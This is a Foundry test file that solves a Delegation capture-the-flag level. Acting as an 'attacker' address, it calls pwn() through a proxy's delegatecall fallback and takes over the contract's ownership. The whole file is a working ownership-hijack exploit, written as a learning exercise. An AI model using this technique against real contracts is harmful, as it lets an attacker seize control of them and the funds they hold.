//SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "../../src/levels/Level06_Delegation.sol";

contract Level06Test is Test {
    Delegation public proxy;
    Delegate public forward;
    address attacker = makeAddr("attacker");

    function setUp() public {
        forward = new Delegate(attacker);
        proxy = new Delegation(address(forward));
    }

    function test_Exploit() public {
        vm.startPrank(attacker);
        (bool success,) = address(proxy).call(abi.encodeWithSignature("pwn()"));
        require(success, "Call failed");

        vm.stopPrank();

        assertEq(proxy.owner(), attacker, "Not owner!");
    }
}
